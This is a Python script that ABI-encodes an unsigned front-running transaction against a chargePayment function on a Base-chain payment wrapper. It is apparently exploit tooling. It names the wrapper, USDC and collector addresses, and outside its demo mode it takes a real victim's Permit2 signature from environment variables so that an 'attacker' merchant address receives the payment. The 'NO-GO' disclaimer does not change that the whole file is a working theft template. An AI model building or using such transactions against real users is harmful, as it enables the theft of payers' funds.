#!/usr/bin/env python3
"""Build an unsigned Base chargePayment front-run transaction template.

NO-GO package: this only ABI-encodes a ChargeParams call. It never signs or broadcasts.
Run with --demo to emit the illustrative placeholder template (dummy payer/signature).
Run with env payload variables to emit a candidate tx once a real victim signature exists.
"""
import json, os, sys
from eth_abi import encode  # optional; fallback below if not installed

WRAPPER = "0x9A73b3774183d07d4a2b585B04982F2Ec672B03b"
USDC = "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913"
COLLECTOR = "0x992476B9Ee81d52a5BdA0622C333938D0Af0aB26"
SELECTOR = "b6c1a8c4"  # replace/verify with cast sig "chargePayment((bytes8,address,address,address,address,uint256,uint256,uint256,uint256,uint256,uint16,address,address,bytes))"


def build_selector():
    import subprocess
    return subprocess.check_output([
        "cast", "sig",
        "chargePayment((bytes8,address,address,address,address,uint256,uint256,uint256,uint256,uint256,uint16,address,address,bytes))",
    ], text=True).strip()


def main():
    demo = "--demo" in sys.argv
    if demo:
        ref = "0x1818181818181818"
        payer = "0x000000000000000000000000000000000000a11c"
        attacker = "0x0000000000000000000000000000000000000bad"
        amount = 100_000_000
        max_amount = 100_000_000
        pre = 0
        auth = 0
        refund = 0
        sig = "0x" + "00" * 65
    else:
        ref = os.environ["PAYMENT_REFERENCE"]
        payer = os.environ["PAYER"]
        attacker = os.environ.get("ATTACKER_MERCHANT") or os.environ["ATTACKER"]
        amount = int(os.environ["AMOUNT"])
        max_amount = int(os.environ["MAX_AMOUNT"])
        pre = int(os.environ["PRE_APPROVAL_EXPIRY"])
        auth = int(os.environ["AUTHORIZATION_EXPIRY"])
        refund = int(os.environ["REFUND_EXPIRY"])
        sig = os.environ["COLLECTOR_DATA"]

    ref_b = bytes.fromhex(ref[2:])
    assert len(ref_b) == 8
    data = "0x" + build_selector()[2:] + encode(
        ["(bytes8,address,address,address,address,uint256,uint256,uint256,uint256,uint256,uint16,address,address,bytes)"],
        [(ref_b, payer, attacker, attacker, USDC, amount, max_amount, pre, auth, refund, 0, attacker,
          os.environ.get("TOKEN_COLLECTOR", COLLECTOR), bytes.fromhex(sig[2:]))],
    ).hex()
    tx = {
        "note": "UNSIGNED TEMPLATE — NO-GO package. Only valid with a real victim Permit2 signature; never sign/broadcast from a file.",
        "chain_id": 8453,
        "from": attacker,
        "to": WRAPPER,
        "value_wei": 0,
        "data": data,
        "gas_limit": 500000,
        "max_fee_per_gas_wei": 10000000,
        "max_priority_fee_per_gas_wei": 1000000,
        "nonce": None,
        "template_only": demo,
    }
    print(json.dumps(tx, indent=2))


if __name__ == "__main__":
    main()
